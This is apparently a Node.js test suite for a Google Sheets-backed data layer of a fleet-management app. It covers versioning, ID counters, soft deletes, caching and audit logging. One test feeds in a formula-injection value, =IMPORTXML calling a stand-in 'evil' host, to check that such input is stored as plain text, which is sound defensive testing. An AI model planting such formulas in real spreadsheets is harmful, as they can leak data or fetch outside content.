'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const { createFakeSheets } = require('./helpers/fakeSheets');
const { createDb } = require('../src/db');
const { SYSTEM_COLUMNS, getTab } = require('../src/config/sheets.map');

// Clearly fake test data only — never real company records.
const VEH = getTab('vehicles');
const HEADER = [...VEH.columns, ...SYSTEM_COLUMNS];
const COUNTERS = [getTab('counters').columns];
const AUDIT = [getTab('auditLog').columns];
const FIXED = new Date('2026-01-15T04:30:00Z'); // 10:00 IST

function fakeVehicle(id, no, extra = {}) {
  const rec = { Vehicle_ID: id, Vehicle_No: no, Vehicle_Type: 'TEST', Status: 'Active', Is_Deleted: false, Version: 1, ...extra };
  return HEADER.map((h) => (rec[h] === undefined ? '' : rec[h]));
}

function setup(vehicleRows = [], { header = HEADER } = {}) {
  const sheets = createFakeSheets({
    Vehicle_Master: [header, ...vehicleRows],
    Counters: COUNTERS.map((r) => [...r]),
    Audit_Log: AUDIT.map((r) => [...r]),
  });
  const db = createDb({ client: sheets, clock: () => FIXED });
  return { sheets, db, repo: db.repo('vehicles') };
}

test('findAll maps rows by header name and hides soft-deleted rows', async () => {
  const { repo } = setup([
    fakeVehicle('VEH-0001', 'TEST-001'),
    fakeVehicle('VEH-0002', 'TEST-002', { Is_Deleted: true }),
  ]);
  const all = await repo.findAll();
  assert.equal(all.length, 1);
  assert.equal(all[0].Vehicle_No, 'TEST-001');
  assert.equal((await repo.findAll({ includeDeleted: true })).length, 2);
});

test('reads work even when system columns have not been added yet', async () => {
  const { repo } = setup([VEH.columns.map((c) => (c === 'Vehicle_ID' ? 'VEH-0001' : 'x'))], { header: VEH.columns });
  assert.equal((await repo.findById('VEH-0001')).Vehicle_ID, 'VEH-0001');
});

test('column order in the sheet does not matter', async () => {
  const reversed = [...HEADER].reverse();
  const row = fakeVehicle('VEH-0001', 'TEST-001');
  const { repo } = setup([[...row].reverse()], { header: reversed });
  assert.equal((await repo.findById('VEH-0001')).Vehicle_No, 'TEST-001');
});

test('insert continues numbering after the highest existing ID', async () => {
  const { repo, sheets } = setup([fakeVehicle('VEH-0001', 'TEST-001'), fakeVehicle('VEH-0087', 'TEST-087')]);
  const created = await repo.insert({ Vehicle_No: 'TEST-NEW', Status: 'Active' }, { userId: 'USR-TEST' });
  assert.equal(created.Vehicle_ID, 'VEH-0088');
  assert.equal(created.Version, 1);
  assert.equal(created.Created_By, 'USR-TEST');
  assert.equal(created.Created_At, '2026-01-15T10:00:00+05:30');
  assert.equal(sheets.tabs.get('Vehicle_Master').length, 4);
  assert.deepEqual(sheets.tabs.get('Counters')[1].slice(0, 3), ['vehicles', 'VEH', 89]);
  const second = await repo.insert({ Vehicle_No: 'TEST-NEW-2' });
  assert.equal(second.Vehicle_ID, 'VEH-0089');
});

test('concurrent inserts never get the same ID', async () => {
  const { repo } = setup([]);
  const results = await Promise.all(Array.from({ length: 10 }, (_, i) => repo.insert({ Vehicle_No: `TEST-${i}` })));
  const ids = results.map((r) => r.Vehicle_ID);
  assert.equal(new Set(ids).size, 10);
  assert.equal((await repo.findAll()).length, 10);
});

test('insert rejects unknown and protected fields', async () => {
  const { repo } = setup([]);
  await assert.rejects(repo.insert({ Hacker: 'x' }), { code: 'VALIDATION_ERROR' });
  await assert.rejects(repo.insert({ Vehicle_ID: 'VEH-9999' }), { code: 'VALIDATION_ERROR' });
  await assert.rejects(repo.insert({ Version: 5 }), { code: 'VALIDATION_ERROR' });
});

test('writes refuse to run until system columns exist', async () => {
  const { repo } = setup([], { header: VEH.columns });
  await assert.rejects(repo.insert({ Vehicle_No: 'TEST' }), { code: 'CONFIG_ERROR', message: /system columns/ });
});

test('formula text is stored as plain text', async () => {
  const { repo, sheets } = setup([]);
  await repo.insert({ Vehicle_No: 'TEST', Notes: '=IMPORTXML("http://evil","//a")' });
  const stored = await repo.findById('VEH-0001');
  assert.equal(stored.Notes, '=IMPORTXML("http://evil","//a")');
  const sent = sheets.tabs.get('Vehicle_Master')[1];
  assert.ok(sent.includes('=IMPORTXML("http://evil","//a")')); // fake strips the apostrophe like Sheets does
});

test('update needs the current version and bumps it', async () => {
  const { repo } = setup([fakeVehicle('VEH-0001', 'TEST-001')]);
  await assert.rejects(repo.update('VEH-0001', { Status: 'Inactive' }, {}), { code: 'VALIDATION_ERROR' });
  const updated = await repo.update('VEH-0001', { Status: 'Inactive' }, { expectedVersion: 1, userId: 'USR-TEST' });
  assert.equal(updated.Version, 2);
  assert.equal(updated.Status, 'Inactive');
  assert.equal(updated.Updated_By, 'USR-TEST');
  assert.equal((await repo.findById('VEH-0001')).Status, 'Inactive');
});

test('stale version returns a conflict', async () => {
  const { repo } = setup([fakeVehicle('VEH-0001', 'TEST-001', { Version: 3 })]);
  await assert.rejects(repo.update('VEH-0001', { Status: 'X' }, { expectedVersion: 2 }), { code: 'CONFLICT' });
});

test('update detects rows moved by hand in the sheet', async () => {
  const { repo, sheets } = setup([fakeVehicle('VEH-0001', 'TEST-001'), fakeVehicle('VEH-0002', 'TEST-002')]);
  // Simulate someone sorting the sheet between our read and our write.
  const realGet = sheets.getValues.bind(sheets);
  let reads = 0;
  sheets.getValues = async (range) => {
    reads += 1;
    if (reads === 2) {
      const rows = sheets.tabs.get('Vehicle_Master');
      [rows[1], rows[2]] = [rows[2], rows[1]];
    }
    return realGet(range);
  };
  // The row is found again in its new place and re-read, so the change lands on the right row, never another one.
  await repo.update('VEH-0001', { Status: 'X' }, { expectedVersion: 1 });
  const rows = sheets.tabs.get('Vehicle_Master');
  const byId = (id) => rows.find((r) => r[VEH.columns.indexOf('Vehicle_ID')] === id);
  assert.equal(byId('VEH-0001')[VEH.columns.indexOf('Status')], 'X');
  assert.equal(byId('VEH-0002')[VEH.columns.indexOf('Status')], 'Active');
});

test('saves keep the kept copy current: no full re-read of the tab after a save', async () => {
  const { repo, sheets } = setup([fakeVehicle('VEH-0001', 'TEST-001'), fakeVehicle('VEH-0002', 'TEST-002')]);
  await repo.findAll(); // fills the copy
  const full = [];
  const realGet = sheets.getValues.bind(sheets);
  sheets.getValues = async (range) => { if (/!A:ZZ$/.test(range)) full.push(range); return realGet(range); };
  await repo.update('VEH-0001', { Status: 'Inactive' }, { expectedVersion: 1 });
  const added = await repo.insert({ Vehicle_No: 'TEST-003', Vehicle_Type: 'Bus' });
  await repo.softDelete('VEH-0002', { expectedVersion: 1 });
  const list = await repo.findAll();
  assert.deepEqual(full, []); // all of that without reading the whole tab
  assert.deepEqual(list.map((r) => [r.Vehicle_ID, r.Status]).sort(), [['VEH-0001', 'Inactive'], [added.Vehicle_ID, added.Status]].sort());
  assert.equal((await repo.findById('VEH-0001')).Version, 2);
});

test('a version changed straight in the sheet is still caught (row re-read before saving)', async () => {
  const { repo, sheets } = setup([fakeVehicle('VEH-0001', 'TEST-001')]);
  await repo.findAll();
  const tab = sheets.tabs.get('Vehicle_Master');
  tab[1][tab[0].indexOf('Version')] = 2; // someone saved it meanwhile
  await assert.rejects(repo.update('VEH-0001', { Status: 'X' }, { expectedVersion: 1 }), { code: 'CONFLICT' });
});

test('softDelete hides the record but keeps the row', async () => {
  const { repo, sheets } = setup([fakeVehicle('VEH-0001', 'TEST-001')]);
  await repo.softDelete('VEH-0001', { expectedVersion: 1 });
  assert.equal(await repo.findById('VEH-0001'), null);
  assert.equal(sheets.tabs.get('Vehicle_Master').length, 2);
  await assert.rejects(repo.update('VEH-0001', { Status: 'X' }, { expectedVersion: 2 }), { code: 'NOT_FOUND' });
});

test('every write is recorded in Audit_Log', async () => {
  const { repo, sheets } = setup([]);
  const v = await repo.insert({ Vehicle_No: 'TEST', Status: 'Active' }, { userId: 'USR-TEST', requestId: 'req-1' });
  await repo.update(v.Vehicle_ID, { Status: 'Inactive' }, { expectedVersion: 1, userId: 'USR-TEST' });
  await repo.softDelete(v.Vehicle_ID, { expectedVersion: 2, userId: 'USR-TEST' });
  const log = sheets.tabs.get('Audit_Log').slice(1);
  assert.deepEqual(log.map((r) => r[3]), ['CREATE', 'UPDATE', 'DELETE']);
  assert.equal(log[0][2], 'USR-TEST');
  assert.equal(log[0][8], 'req-1');
  assert.equal(log[0][6], '');
  assert.equal(JSON.parse(log[1][6]).Status, 'Active');
});

test('duplicate IDs and missing ID column are reported as configuration errors', async () => {
  const dup = setup([fakeVehicle('VEH-0001', 'A'), fakeVehicle('VEH-0001', 'B')]);
  await assert.rejects(dup.repo.update('VEH-0001', { Status: 'X' }, { expectedVersion: 1 }), { code: 'CONFIG_ERROR' });
  const noId = setup([], { header: ['Vehicle_No'] });
  await assert.rejects(noId.repo.findAll(), { code: 'CONFIG_ERROR' });
});

test('report tabs are read-only', async () => {
  const sheets = createFakeSheets({ Cleaning_Monthly_Summary: [getTab('cleaningSummary').columns] });
  const repo = createDb({ client: sheets }).repo('cleaningSummary');
  await assert.rejects(repo.insert({ Month: 'x' }), { code: 'CONFIG_ERROR' });
});

test('reads are cached and a write clears the cache', async () => {
  const { repo, sheets } = setup([fakeVehicle('VEH-0001', 'TEST-001')]);
  await repo.findAll();
  await repo.findAll();
  assert.equal(sheets.calls.filter((c) => c[0] === 'get').length, 1);
  await repo.update('VEH-0001', { Status: 'X' }, { expectedVersion: 1 });
  assert.equal((await repo.findById('VEH-0001')).Status, 'X');
});

test('missing tab gives a clear configuration error', async () => {
  const sheets = createFakeSheets({});
  const repo = createDb({ client: sheets }).repo('trips');
  await assert.rejects(repo.findAll(), { code: 'CONFIG_ERROR', message: /Trip_Transactions/ });
});

test('findAll: rows are shared read-only records; saves and re-reads move the change counters', async () => {
  const { createFakeSheets } = require('./helpers/fakeSheets');
  const { createDb } = require('../src/db');
  const { TABS, SYSTEM_COLUMNS } = require('../src/config/sheets.map');
  const cols = [...TABS.routes.columns, ...SYSTEM_COLUMNS];
  const row = (id, name) => cols.map((c) => ({ Route_ID: id, Route_Name: name, Is_Deleted: 'FALSE', Version: 1 }[c] ?? ''));
  const client = createFakeSheets({ Route_Master: [cols, row('RTE-0001', 'Fake A'), row('RTE-0002', 'Fake B')], Counters: [['Entity', 'Last_Number']], Audit_Log: [['Audit_ID']] });
  const db = createDb({ client, cacheTtlMs: 60000 });
  const repo = db.repo('routes');
  const rows = await repo.findAll();
  assert.equal(rows.length, 2);
  assert.throws(() => { rows[0].Route_Name = 'x'; }, TypeError);
  rows.sort((a, b) => b.Route_ID.localeCompare(a.Route_ID)); // the array itself is the caller's
  assert.equal((await repo.findAll())[0].Route_ID, 'RTE-0001');
  const v0 = db.cache.version; const w0 = db.cache.writes;
  await repo.update('RTE-0002', { Route_Name: 'Fake B2' }, { expectedVersion: 1 });
  assert.ok(db.cache.version > v0 && db.cache.writes > w0);
  assert.equal((await repo.findAll()).find((r) => r.Route_ID === 'RTE-0002').Route_Name, 'Fake B2');
  const copy = await repo.findById('RTE-0001');
  copy.Route_Name = 'changed copy'; // findById still gives a private copy
  assert.equal((await repo.findById('RTE-0001')).Route_Name, 'Fake A');
});
